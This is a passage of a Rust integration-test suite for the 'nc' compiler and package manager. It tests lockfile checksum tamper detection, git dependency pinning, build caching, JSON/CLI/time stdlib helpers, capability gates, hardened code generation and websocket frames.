    // 4. `nc check` and `nc build` preflight also reject the tampered lockfile
    let chk = Command::new(nc_bin())
        .args(["check", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!chk.status.success());
    assert!(
        String::from_utf8_lossy(&chk.stderr).contains("E249_PKG_CHECKSUM_MISMATCH"),
        "stderr: {}",
        String::from_utf8_lossy(&chk.stderr)
    );
    let out_bin = dir.join(if cfg!(windows) { "demo.exe" } else { "demo" });
    let bld = Command::new(nc_bin())
        .args(["build", "--manifest", manifest.to_str().unwrap(), "-o", out_bin.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!bld.status.success());
    assert!(
        String::from_utf8_lossy(&bld.stderr).contains("E249_PKG_CHECKSUM_MISMATCH"),
        "stderr: {}",
        String::from_utf8_lossy(&bld.stderr)
    );

    // 5. Legacy lockfiles without `checksum` remain readable/verifiable
    fs::write(&dep, "mod helper\n\npub fn add1(x: i64) -> i64 {\n    return x + 1\n}\n").unwrap();
    let legacy: String = lock
        .lines()
        .filter(|l| !l.trim_start().starts_with("checksum ="))
        .collect::<Vec<_>>()
        .join("\n")
        + "\n";
    fs::write(dir.join("nc.lock"), &legacy).unwrap();
    assert!(!legacy.contains("checksum ="));
    let legacy_ok = Command::new(nc_bin())
        .args(["lock", "--check", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        legacy_ok.status.success(),
        "legacy lockfile should still verify: {}",
        String::from_utf8_lossy(&legacy_ok.stderr)
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn v25_pkg_git_dependency_fetch_pin_offline() {
    use std::fs;
    use std::path::Path;
    use std::process::Command;

    if Command::new("git").arg("--version").output().is_err() {
        eprintln!("skipping git dependency test: git is not available on PATH");
        return;
    }

    let dir = std::env::temp_dir().join(format!("nc_pkg_git_{}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    let repo = dir.join("gitlib_src");
    let project = dir.join("project");
    fs::create_dir_all(&repo).unwrap();
    fs::create_dir_all(&project).unwrap();

    let git = |cwd: &Path, args: &[&str]| {
        let out = Command::new("git")
            .arg("-C")
            .arg(cwd)
            .args(args)
            .env("GIT_TERMINAL_PROMPT", "0")
            .output()
            .expect("run git");
        assert!(
            out.status.success(),
            "git {:?} failed: {}",
            args,
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8_lossy(&out.stdout).trim().to_string()
    };

    // Build a local git repo with a lightweight tag and an annotated tag.
    git(&repo, &["init", "-q"]);
    git(&repo, &["config", "user.email", "ci@example.invalid"]);
    git(&repo, &["config", "user.name", "Nomancry CI"]);
    git(&repo, &["config", "commit.gpgsign", "false"]);
    fs::write(
        repo.join("nc.toml"),
        "[package]\nname = \"gitlib\"\nversion = \"1.0.0\"\nentry = \"lib.nc\"\n",
    )
    .unwrap();
    fs::write(
        repo.join("lib.nc"),
        "mod gitlib\n\npub fn greet() -> str uses [IO] {\n    print(\"gitlib-v1\")\n    return \"gitlib-v1\"\n}\n",
    )
    .unwrap();
    git(&repo, &["add", "."]);
    git(&repo, &["commit", "-q", "-m", "v1.0.0"]);
    git(&repo, &["tag", "v1.0.0"]);
    let rev_v1 = git(&repo, &["rev-parse", "v1.0.0^{commit}"]);

    fs::write(
        repo.join("lib.nc"),
        "mod gitlib\n\npub fn greet() -> str uses [IO] {\n    print(\"gitlib-v2\")\n    return \"gitlib-v2\"\n}\n",
    )
    .unwrap();
    git(&repo, &["add", "."]);
    git(&repo, &["commit", "-q", "-m", "v1.1.0"]);
    git(&repo, &["tag", "-a", "v1.1.0", "-m", "release v1.1.0"]);
    let rev_v2 = git(&repo, &["rev-parse", "v1.1.0^{commit}"]);

    let repo_url = repo.to_string_lossy().replace('\\', "/");
    let manifest = project.join("nc.toml");
    fs::write(project.join("main.nc"), "mod main\n\nfn main() -> i64 {\n    return 0\n}\n").unwrap();

    // 1. Capability budget is enforced for fetched git deps (E214)
    fs::write(
        &manifest,
        format!(
            "[package]\nname = \"gitapp\"\nversion = \"0.1.0\"\nentry = \"main.nc\"\n\n[dependencies]\ngitlib = {{ git = \"{}\", tag = \"v1.0.0\" }}\n\n[dep_caps]\ngitlib = []\n",
            repo_url
        ),
    )
    .unwrap();
    let over_budget = Command::new(nc_bin())
        .args(["lock", "--ai", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!over_budget.status.success(), "expected E214 for git dep");
    assert!(
        String::from_utf8_lossy(&over_budget.stdout).contains("E214_DEPENDENCY_CAP_EXCEEDED"),
        "stdout: {}",
        String::from_utf8_lossy(&over_budget.stdout)
    );

    // 2. With a sufficient budget, lightweight tag resolves + pins exact SHA + checksum
    fs::write(
        &manifest,
        format!(
            "[package]\nname = \"gitapp\"\nversion = \"0.1.0\"\nentry = \"main.nc\"\n\n[dependencies]\ngitlib = {{ git = \"{}\", tag = \"v1.0.0\" }}\n\n[dep_caps]\ngitlib = [\"IO\"]\n",
            repo_url
        ),
    )
    .unwrap();
    let lock1 = Command::new(nc_bin())
        .args(["lock", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(lock1.status.success(), "git lock failed: {}", String::from_utf8_lossy(&lock1.stderr));
    let lock_text = fs::read_to_string(project.join("nc.lock")).unwrap();
    assert!(lock_text.contains(&format!("rev = \"{}\"", rev_v1)), "lock: {}", lock_text);
    assert!(lock_text.contains("checksum = \"sha256:"), "lock: {}", lock_text);
    assert!(lock_text.contains("git = "), "lock: {}", lock_text);
    assert!(lock_text.contains("reference = \"tag:v1.0.0\""), "lock: {}", lock_text);
    let cached_lib = project.join(".nc").join("deps").join("gitlib").join("lib.nc");
    assert!(cached_lib.exists(), "expected cached checkout at {}", cached_lib.display());

    let check1 = Command::new(nc_bin())
        .args(["lock", "--check", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(check1.status.success(), "lock --check failed: {}", String::from_utf8_lossy(&check1.stderr));

    // 3. Tampering with the cached checkout is detected (E249)
    let orig = fs::read_to_string(&cached_lib).unwrap();
    fs::write(&cached_lib, orig.replace("gitlib-v1", "gitlib-evil")).unwrap();
    let tampered = Command::new(nc_bin())
        .args(["lock", "--check", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!tampered.status.success());
    assert!(
        String::from_utf8_lossy(&tampered.stderr).contains("E249_PKG_CHECKSUM_MISMATCH"),
        "stderr: {}",
        String::from_utf8_lossy(&tampered.stderr)
    );
    fs::write(&cached_lib, &orig).unwrap();
    let restored = Command::new(nc_bin())
        .args(["lock", "--check", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(restored.status.success(), "restored cache should verify: {}", String::from_utf8_lossy(&restored.stderr));

    // 4. Annotated tag resolves to the peeled commit
    fs::write(
        &manifest,
        format!(
            "[package]\nname = \"gitapp\"\nversion = \"0.1.0\"\nentry = \"main.nc\"\n\n[dependencies]\ngitlib = {{ git = \"{}\", tag = \"v1.1.0\" }}\n\n[dep_caps]\ngitlib = [\"IO\"]\n",
            repo_url
        ),
    )
    .unwrap();
    let lock2 = Command::new(nc_bin())
        .args(["lock", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(lock2.status.success(), "git lock v1.1.0 failed: {}", String::from_utf8_lossy(&lock2.stderr));
    let lock_text2 = fs::read_to_string(project.join("nc.lock")).unwrap();
    assert!(lock_text2.contains(&format!("rev = \"{}\"", rev_v2)), "lock: {}", lock_text2);
    let cached_lib2 = fs::read_to_string(&cached_lib).unwrap();
    assert!(cached_lib2.contains("gitlib-v2"), "expected checkout at v1.1.0: {}", cached_lib2);

    // 5. Offline rebuild from cache when pinned: remove the remote repo entirely.
    fs::remove_dir_all(&repo).unwrap();
    let relock_offline = Command::new(nc_bin())
        .args(["lock", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        relock_offline.status.success(),
        "offline re-lock from cache failed: {}",
        String::from_utf8_lossy(&relock_offline.stderr)
    );
    let lock_text3 = fs::read_to_string(project.join("nc.lock")).unwrap();
    assert!(lock_text3.contains(&format!("rev = \"{}\"", rev_v2)), "lock: {}", lock_text3);

    // 6. Removing the pin forces network resolution, which now fails clearly (E240)
    fs::remove_file(project.join("nc.lock")).unwrap();
    let no_pin = Command::new(nc_bin())
        .args(["lock", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!no_pin.status.success(), "expected failure without pin and without remote");
    assert!(
        String::from_utf8_lossy(&no_pin.stderr).contains("E240_PKG_FETCH_FAILED"),
        "stderr: {}",
        String::from_utf8_lossy(&no_pin.stderr)
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn v25_build_cache_hit_miss_and_invalidation() {
    use std::fs;
    let dir = std::env::temp_dir().join(format!("nc_build_cache_{}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).unwrap();

    let util = dir.join("util.nc");
    let src = dir.join("app.nc");
    fs::write(&util, "mod util\n\npub fn msg() -> str {\n    return \"v1\"\n}\n").unwrap();
    fs::write(
        &src,
        "mod app\nimport util\n\nfn main() -> unit uses [IO] {\n    print(msg())\n}\n",
    )
    .unwrap();
    let bin = dir.join(if cfg!(windows) { "cached_app.exe" } else { "cached_app" });
    let build = |extra: &[&str]| {
        let mut args: Vec<String> = vec!["build".into()];
        for e in extra {
            args.push((*e).into());
        }
        args.push(src.to_str().unwrap().into());
        args.push("-o".into());
        args.push(bin.to_str().unwrap().into());
        Command::new(nc_bin()).args(&args).output().unwrap()
    };
    let run_bin = || {
        let out = Command::new(&bin).output().unwrap();
        assert!(out.status.success());
        stdout_norm(&out).trim().to_string()
    };

    // 1. First build misses and populates .nc/cache
    let b1 = build(&[]);
    assert!(b1.status.success(), "stderr: {}", String::from_utf8_lossy(&b1.stderr));
    assert!(!String::from_utf8_lossy(&b1.stderr).contains("cached build"));
    assert_eq!(run_bin(), "v1");
    let cache_dir = dir.join(".nc").join("cache");
    assert!(cache_dir.is_dir(), "expected project-local .nc/cache");
    let count_cache = || fs::read_dir(&cache_dir).map(|rd| rd.count()).unwrap_or(0);
    let n1 = count_cache();
    assert!(n1 >= 1, "expected at least one cache artifact");

    // 2. Unchanged rebuild hits the cache
    let b2 = build(&[]);
    assert!(b2.status.success(), "stderr: {}", String::from_utf8_lossy(&b2.stderr));
    assert!(
        String::from_utf8_lossy(&b2.stderr).contains("nc: cached build ->"),
        "stderr: {}",
        String::from_utf8_lossy(&b2.stderr)
    );
    assert_eq!(run_bin(), "v1");

    // 3. Editing an imported module invalidates the cache
    fs::write(&util, "mod util\n\npub fn msg() -> str {\n    return \"v2\"\n}\n").unwrap();
    let b3 = build(&[]);
    assert!(b3.status.success(), "stderr: {}", String::from_utf8_lossy(&b3.stderr));
    assert!(
        !String::from_utf8_lossy(&b3.stderr).contains("cached build"),
        "module edit must invalidate cache: {}",
        String::from_utf8_lossy(&b3.stderr)
    );
    assert_eq!(run_bin(), "v2");
    assert!(count_cache() > n1, "expected a new cache artifact for changed input");

    // 4. Flag changes (--release) miss, then hit on repeat
    let b4 = build(&["--release"]);
    assert!(b4.status.success(), "stderr: {}", String::from_utf8_lossy(&b4.stderr));
    assert!(!String::from_utf8_lossy(&b4.stderr).contains("cached build"));
    assert_eq!(run_bin(), "v2");
    let b5 = build(&["--release"]);
    assert!(b5.status.success(), "stderr: {}", String::from_utf8_lossy(&b5.stderr));
    assert!(
        String::from_utf8_lossy(&b5.stderr).contains("nc: cached build ->"),
        "stderr: {}",
        String::from_utf8_lossy(&b5.stderr)
    );

    // 5. --no-cache bypasses cache hits and still produces a correct binary
    fs::write(&util, "mod util\n\npub fn msg() -> str {\n    return \"v3\"\n}\n").unwrap();
    let b6 = build(&["--no-cache"]);
    assert!(b6.status.success(), "stderr: {}", String::from_utf8_lossy(&b6.stderr));
    assert!(
        !String::from_utf8_lossy(&b6.stderr).contains("cached build"),
        "stderr: {}",
        String::from_utf8_lossy(&b6.stderr)
    );
    assert_eq!(run_bin(), "v3");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn v26_practical_stdlib_json_cli_time() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("nc_v26_stdlib_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();
    let src = tmp.join("practical.nc");

    let code = r#"mod practical

fn main() -> unit uses [CLI, IO, Env, Clock] {
  // --- JSON strict validation ---
  print_bool(json_is_valid("{\"a\":[1,2,{\"b\":null}],\"c\":\"x\"}"))
  print_bool(json_is_valid(""))
  print_bool(json_is_valid("{"))
  print_bool(json_is_valid("[1,]"))
  print_bool(json_is_valid("{\"a\":1,}"))
  print_bool(json_is_valid("{\"a\":01}"))
  print_bool(json_is_valid("{\"a\":1} extra"))
  print_bool(json_is_valid("\"unterminated"))
  print_bool(json_is_valid("tru"))
  print_bool(json_is_valid(" 42 "))

  // --- typed accessors + missing/wrong-type keys ---
  let j = "{\"s\":\"a\\\"b\\\\c\\/d\\t\\n\\r\\b\\f\",\"u\":\"caf\\u00e9\",\"emoji\":\"\\ud83d\\ude00\",\"lone\":\"\\ud800\",\"n\":-42,\"max\":9223372036854775807,\"min\":-9223372036854775808,\"over\":9223372036854775808,\"flt\":1.5,\"exp\":1e3,\"ok\":true,\"no\":false,\"strbool\":\"true\",\"obj\":{\"inner\":1},\"arr\":[1, \"two\", false]}"
  print_bool(json_is_valid(j))
  print_bool(json_has_key(j, "n"))
  print_bool(json_has_key(j, "missing"))
  print_bool(json_has_key(j, "inner"))
  match json_get_str(j, "s") { Some(v) => print(v), None => print("none") }
  match json_get_str(j, "u") { Some(v) => print(v), None => print("none") }
  match json_get_str(j, "emoji") { Some(v) => print(v), None => print("none") }
  match json_get_str(j, "lone") { Some(v) => print(v), None => print("none") }
  match json_get_str(j, "n") { Some(v) => print(v), None => print("none") }
  match json_get_i64(j, "n") { Some(v) => print_i64(v), None => print("none") }
  match json_get_i64(j, "max") { Some(v) => print(i64_to_str(v)), None => print("none") }
  match json_get_i64(j, "min") { Some(v) => print(i64_to_str(v)), None => print("none") }
  match json_get_i64(j, "over") { Some(v) => print_i64(v), None => print("none") }
  match json_get_i64(j, "flt") { Some(v) => print_i64(v), None => print("none") }
  match json_get_i64(j, "exp") { Some(v) => print_i64(v), None => print("none") }
  match json_get_i64(j, "s") { Some(v) => print_i64(v), None => print("none") }
  match json_get_bool(j, "ok") { Some(v) => print_bool(v), None => print("none") }
  match json_get_bool(j, "no") { Some(v) => print_bool(v), None => print("none") }
  match json_get_bool(j, "strbool") { Some(v) => print_bool(v), None => print("none") }
  match json_get_bool(j, "n") { Some(v) => print_bool(v), None => print("none") }

  // --- JSON arrays ---
  match json_array_len("[1, \"two\", false, {\"a\": [2]}]") { Some(v) => print_i64(v), None => print("none") }
  match json_array_len("[]") { Some(v) => print_i64(v), None => print("none") }
  match json_array_len("{}") { Some(v) => print_i64(v), None => print("none") }
  match json_array_at("[1, \"two\", {\"a\": 2}]", 1) { Some(v) => print(v), None => print("none") }
  match json_array_at("[1, \"two\", {\"a\": 2}]", 2) { Some(v) => print(v), None => print("none") }
  match json_array_at("[1, \"two\"]", 5) { Some(v) => print(v), None => print("none") }
  match json_array_at("[1, \"two\"]", -1) { Some(v) => print(v), None => print("none") }

  // --- encoder helpers ---
  print(json_quote("a\"b\nc"))
  match json_get_str(j, "s") { Some(v) => print(json_escape(v)), None => print("none") }
  match json_get_str("{\"k\":\"\\u0001\\b\\f\"}", "k") { Some(v) => print(json_quote(v)), None => print("none") }
  print(json_encode_bool(true))
  print(json_encode_bool(false))
  let mut empty_items: vec[str] = vec[str]()
  print(json_array_build(empty_items))
  let mut items: vec[str] = vec[str]()
  items.push(json_quote("hi"))
  items.push(i64_to_str(7))
  items.push(json_encode_bool(false))
  print(json_array_build(items))
  let mut empty_keys: vec[str] = vec[str]()
  let mut empty_vals: vec[str] = vec[str]()
  print(json_object_build(empty_keys, empty_vals))
  let mut ks: vec[str] = vec[str]()
  ks.push("k\"1")
  ks.push("n")
  let mut vs: vec[str] = vec[str]()
  vs.push(json_quote("v1"))
  vs.push(i64_to_str(9))
  let built = json_object_build(ks, vs)
  print(built)
  print_bool(json_is_valid(built))
  print_bool(json_has_key(built, "k\"1"))
  match json_get_i64(built, "n") { Some(v) => print_i64(v), None => print("none") }

  // --- CLI flags ---
  match cli_flag("port") { Some(v) => print(v), None => print("none") }
  match cli_flag("--port") { Some(v) => print(v), None => print("none") }
  match cli_flag("name") { Some(v) => print(v), None => print("none") }
  match cli_flag("verbose") { Some(v) => print(v), None => print("none") }
  match cli_flag("missing") { Some(v) => print(v), None => print("none") }
  match cli_flag("por") { Some(v) => print(v), None => print("none") }
  print_bool(cli_has_flag("port"))
  print_bool(cli_has_flag("--verbose"))
  print_bool(cli_has_flag("missing"))

  // --- UTC time format / parse ---
  print(time_format_utc(0, "%Y-%m-%dT%H:%M:%SZ"))
  print(time_format_utc(-1, "%Y-%m-%dT%H:%M:%S"))
  print(time_format_utc(1709209845000, "%Y-%m-%d %H:%M:%S"))
  print(time_format_utc(1709209845000, "%y/%m/%d %% %s"))
  print(time_format_utc(951782400000, "%Y-%m-%dT%H:%M:%SZ"))
  print(time_format_utc(-62135596800000, "%Y-%m-%dT%H:%M:%SZ"))
  print(time_format_utc(253402300799000, "%Y-%m-%dT%H:%M:%SZ"))
  match time_parse_utc("2024-02-29T12:30:45Z") { Ok(v) => print_i64(v), Err(e) => print(e) }
  match time_parse_utc("2000-02-29T00:00:00Z") { Ok(v) => print_i64(v), Err(e) => print(e) }
  match time_parse_utc("2024-01-01T02:00:00+02:00") { Ok(v) => print_i64(v), Err(e) => print(e) }
  match time_parse_utc("2024-01-01T00:00:00-05:30") { Ok(v) => print_i64(v), Err(e) => print(e) }
  match time_parse_utc("2024-01-01T00:00:00.5Z") { Ok(v) => print_i64(v), Err(e) => print(e) }
  match time_parse_utc("2024-01-01T00:00:00.1234Z") { Ok(v) => print_i64(v), Err(e) => print(e) }
  match time_parse_utc("2024-01-01") { Ok(v) => print_i64(v), Err(e) => print(e) }
  match time_parse_utc("0001-01-01T00:00:00Z") { Ok(v) => print_i64(v), Err(e) => print(e) }
  match time_parse_utc("9999-12-31T23:59:59Z") { Ok(v) => print_i64(v), Err(e) => print(e) }
  match time_parse_utc("2023-02-29T12:30:45Z") { Ok(v) => print_i64(v), Err(e) => print(e) }
  match time_parse_utc("1900-02-29T00:00:00Z") { Ok(v) => print_i64(v), Err(e) => print(e) }
  match time_parse_utc("2024-13-01T00:00:00Z") { Ok(v) => print_i64(v), Err(e) => print(e) }
  match time_parse_utc("2024-04-31T00:00:00Z") { Ok(v) => print_i64(v), Err(e) => print(e) }
  match time_parse_utc("2024-01-01T25:00:00Z") { Ok(v) => print_i64(v), Err(e) => print(e) }
  match time_parse_utc("2024-01-01T00:00:00+25:00") { Ok(v) => print_i64(v), Err(e) => print(e) }
  match time_parse_utc("not-a-time") { Ok(v) => print_i64(v), Err(e) => print(e) }
  print_bool(clock_now_s() > 0)
  print_bool(clock_now_ns() > clock_now_s() * 1000000000)
}
"#;
    fs::write(&src, code).unwrap();

    let out = Command::new(nc_bin())
        .args([
            "run",
            src.to_str().unwrap(),
            "--",
            "--port=8080",
            "--name",
            "demo",
            "--verbose",
        ])
        .output()
        .expect("nc run v26 practical stdlib");
    assert!(
        out.status.success(),
        "stderr:\n{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = stdout_norm(&out);
    let lines: Vec<&str> = stdout.lines().collect();
    let expected: Vec<&str> = vec![
        "true",
        "false",
        "false",
        "false",
        "false",
        "false",
        "false",
        "false",
        "false",
        "true",
        "true",
        "true",
        "false",
        "false",
        "a\"b\\c/d\t",
        "\r\u{8}\u{c}",
        "caf\u{e9}",
        "\u{1F600}",
        "\u{fffd}",
        "none",
        "-42",
        "9223372036854775807",
        "-9223372036854775808",
        "none",
        "none",
        "none",
        "none",
        "true",
        "false",
        "none",
        "none",
        "4",
        "0",
        "none",
        "\"two\"",
        "{\"a\": 2}",
        "none",
        "none",
        "\"a\\\"b\\nc\"",
        "a\\\"b\\\\c/d\\t\\n\\r\\b\\f",
        "\"\\u0001\\b\\f\"",
        "true",
        "false",
        "[]",
        "[\"hi\",7,false]",
        "{}",
        "{\"k\\\"1\":\"v1\",\"n\":9}",
        "true",
        "true",
        "9",
        "8080",
        "8080",
        "demo",
        "",
        "none",
        "none",
        "true",
        "true",
        "false",
        "1970-01-01T00:00:00Z",
        "1969-12-31T23:59:59",
        "2024-02-29 12:30:45",
        "24/02/29 % 1709209845",
        "2000-02-29T00:00:00Z",
        "0001-01-01T00:00:00Z",
        "9999-12-31T23:59:59Z",
        "1709209845000",
        "951782400000",
        "1704067200000",
        "1704087000000",
        "1704067200500",
        "1704067200123",
        "1704067200000",
        "-62135596800000",
        "253402300799000",
        "invalid UTC timestamp",
        "invalid UTC timestamp",
        "invalid UTC timestamp",
        "invalid UTC timestamp",
        "invalid UTC timestamp",
        "invalid UTC timestamp",
        "invalid UTC timestamp",
        "true",
        "true",
    ];
    assert_eq!(lines, expected);
    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v26_practical_stdlib_capability_gates() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("nc_v26_caps_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();

    let no_env = tmp.join("no_env.nc");
    fs::write(
        &no_env,
        r#"mod no_env
fn main() -> unit uses [IO] {
    let _ = cli_flag("port")
    let _ = cli_has_flag("verbose")
    print("x")
}
"#,
    )
    .unwrap();
    let out = Command::new(nc_bin())
        .args(["check", no_env.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        !out.status.success()
            && String::from_utf8_lossy(&out.stderr).contains("E204_MISSING_CAPABILITY"),
        "expected E204 for cli_flag without CLI:\n{}",
        String::from_utf8_lossy(&out.stderr)
    );

    let no_clock = tmp.join("no_clock.nc");
    fs::write(
        &no_clock,
        r#"mod no_clock
fn main() -> unit uses [IO] {
    print_i64(clock_now_s())
}
"#,
    )
    .unwrap();
    let out = Command::new(nc_bin())
        .args(["check", no_clock.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        !out.status.success()
            && String::from_utf8_lossy(&out.stderr).contains("E204_MISSING_CAPABILITY"),
        "expected E204 for clock_now_s without Clock:\n{}",
        String::from_utf8_lossy(&out.stderr)
    );

    // Pure time format/parse and JSON helpers require no capability.
    let pure = tmp.join("pure.nc");
    fs::write(
        &pure,
        r#"mod pure
fn main() -> unit uses [IO] {
    print(time_format_utc(0, "%Y-%m-%d"))
    match time_parse_utc("1970-01-01") {
        Ok(v) => print_i64(v),
        Err(e) => print(e),
    }
    print_bool(json_is_valid("[1]"))
}
"#,
    )
    .unwrap();
    let out = Command::new(nc_bin())
        .args(["check", pure.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "pure helpers should not require capabilities:\n{}",
        String::from_utf8_lossy(&out.stderr)
    );

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v27_hardened_mtd_and_barriers() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("nc_v27_mtd_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();

    let src = tmp.join("mtd.nc");
    fs::write(
        &src,
        r#"mod mtd

struct Packet {
    a: i64,
    b: i64,
    c: i64,
    d: i64,
}

enum Stage {
    Alpha,
    Beta,
    Gamma,
    Delta,
    Epsilon,
}

fn use_secret(x: i64) -> i64 {
    let k: secret[i64] = secret(x)
    return declassify(k)
}

fn stage_code(s: Stage) -> i64 {
    let code: i64 = match s {
        Stage.Alpha => 0,
        Stage.Beta => 1,
        Stage.Gamma => 2,
        Stage.Delta => 3,
        Stage.Epsilon => 4,
    }
    return code
}

fn main() -> unit uses [IO] {
    let p = Packet { a: 10, b: 20, c: 30, d: 40 }
    print_i64(p.a)
    print_i64(p.b)
    print_i64(p.c)
    print_i64(p.d)
    print_i64(stage_code(Stage.Gamma))
    print_i64(use_secret(7))
}
"#,
    )
    .unwrap();

    let c111 = Command::new(nc_bin())
        .env("NC_MTD_SEED", "111")
        .args(["emit-c", "--hardened", src.to_str().unwrap()])
        .output()
        .expect("emit-c --hardened seed 111");
    assert!(
        c111.status.success(),
        "emit-c 111 failed: {}",
        String::from_utf8_lossy(&c111.stderr)
    );
    let c222 = Command::new(nc_bin())
        .env("NC_MTD_SEED", "222")
        .args(["emit-c", "--hardened", src.to_str().unwrap()])
        .output()
        .expect("emit-c --hardened seed 222");
    assert!(
        c222.status.success(),
        "emit-c 222 failed: {}",
        String::from_utf8_lossy(&c222.stderr)
    );

    let s111 = stdout_norm(&c111);
    let s222 = stdout_norm(&c222);

    // Side-channel barrier must appear right before nc_zeroize when secret[i64] leaves scope.
    let barrier = "nc_secret_barrier(&k, sizeof(k));";
    let zeroize = "nc_zeroize(&k, sizeof(k));";
    let has_barrier_before_zeroize = s111
        .lines()
        .map(str::trim)
        .collect::<Vec<_>>()
        .windows(2)
        .any(|w| w == [barrier, zeroize]);
    assert!(
        has_barrier_before_zeroize,
        "expected nc_secret_barrier before nc_zeroize for secret k"
    );

    // Extract struct Packet definition and enum Stage tag defines.
    let extract_struct = |c: &str| -> String {
        let end_marker = "} nc_struct_Packet;";
        let end = c.find(end_marker).expect("struct Packet");
        let before = &c[..end];
        let s_start = before.rfind("typedef struct {").expect("struct start");
        c[s_start..end + end_marker.len()].to_string()
    };
    let extract_tags = |c: &str| -> Vec<String> {
        c.lines()
            .filter(|l| l.starts_with("#define NC_TAG_Stage_"))
            .map(|l| l.to_string())
            .collect()
    };

    let p111 = extract_struct(&s111);
    let p222 = extract_struct(&s222);
    let t111 = extract_tags(&s111);
    let t222 = extract_tags(&s222);
    assert!(
        p111 != p222 || t111 != t222,
        "expected MTD seed 111 vs 222 to vary struct field order or enum tag numbering\np111:\n{}\np222:\n{}\nt111: {:?}\nt222: {:?}",
        p111,
        p222,
        t111,
        t222
    );

    // Both hardened binaries must build and run with identical output.
    let bin111 = tmp.join(if cfg!(windows) { "mtd111.exe" } else { "mtd111" });
    let bin222 = tmp.join(if cfg!(windows) { "mtd222.exe" } else { "mtd222" });
    let b111 = Command::new(nc_bin())
        .env("NC_MTD_SEED", "111")
        .args(["build", "--hardened", "--no-cache", src.to_str().unwrap(), "-o", bin111.to_str().unwrap()])
        .output()
        .expect("build hardened 111");
    assert!(
        b111.status.success(),
        "build 111 failed: {}",
        String::from_utf8_lossy(&b111.stderr)
    );
    let b222 = Command::new(nc_bin())
        .env("NC_MTD_SEED", "222")
        .args(["build", "--hardened", "--no-cache", src.to_str().unwrap(), "-o", bin222.to_str().unwrap()])
        .output()
        .expect("build hardened 222");
    assert!(
        b222.status.success(),
        "build 222 failed: {}",
        String::from_utf8_lossy(&b222.stderr)
    );

    let r111 = Command::new(&bin111).output().expect("run 111");
    let r222 = Command::new(&bin222).output().expect("run 222");
    assert!(r111.status.success(), "run 111 failed");
    assert!(r222.status.success(), "run 222 failed");
    assert_eq!(stdout_norm(&r111).trim(), "10\n20\n30\n40\n2\n7");
    assert_eq!(stdout_norm(&r222).trim(), "10\n20\n30\n40\n2\n7");

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v27_ws_frames_and_streaming() {
    let src = r#"
mod v27_ws_frames_and_streaming

fn dispatch_route(pattern: str, path: str, handler: fn(str) -> str) -> str {
    if http_route_match(pattern, path) {
        return handler(path)
    }
    return "404"
}

pub fn main() uses [IO] {
    let encoded = ws_encode_text_frame("hi")
    print(encoded)
    match ws_decode_frame("81026869") {
        Some(s) => print(s),
        None => print("bad"),
    }
    match ws_decode_frame("818537fa213d7f9f4d5158") {
        Some(s) => print(s),
        None => print("bad"),
    }
    match ws_decode_frame("zz") {
        Some(_) => print("bad"),
        None => print("malformed_zz_ok"),
    }
    match ws_decode_frame("8105") {
        Some(_) => print("bad"),
        None => print("truncated_ok"),
    }
    let handler = fn(p: str) -> str { return str_concat("handled:", p) }
    print(dispatch_route("/ws/:room", "/ws/alpha?v=1", handler))
    print(dispatch_route("/ws/:room", "/other/path", handler))
    stdout_write("stream-")
    stdout_write("ok")
    stdout_flush()
}
"#;
    let tmp = std::env::temp_dir().join(format!("nc_v27_ws_frames_{}.nc", std::process::id()));
    std::fs::write(&tmp, src).unwrap();
    let run = Command::new(nc_bin())
        .args(["run", tmp.to_str().unwrap()])
        .output()
        .unwrap();
    let _ = std::fs::remove_file(&tmp);
    assert!(
        run.status.success(),
        "stderr:\n{}",
        String::from_utf8_lossy(&run.stderr)
    );
    let out = stdout_norm(&run);
    assert_eq!(
        out,
        "81026869\nhi\nHello\nmalformed_zz_ok\ntruncated_ok\nhandled:/ws/alpha?v=1\n404\nstream-ok"
    );
}

#[test]
fn v27_hwkey_seal_roundtrip_and_cap() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("nc_v27_hwkey_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();

    // 1. Missing Crypto.HardwareKey capability must fail with E204_MISSING_CAPABILITY.
    let no_cap = tmp.join("no_cap.nc");
    fs::write(
        &no_cap,
        r#"mod no_cap
fn main() -> unit uses [IO] {
    match hwkey_seal("nc-hw-secret") {
        Ok(b) => print(b),
        Err(e) => print(e),
    }
}
"#,
    )
    .unwrap();
    let out = Command::new(nc_bin())
        .args(["check", no_cap.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        !out.status.success()
            && String::from_utf8_lossy(&out.stderr).contains("E204_MISSING_CAPABILITY"),
        "expected E204 for hwkey_seal without Crypto.HardwareKey:\n{}",
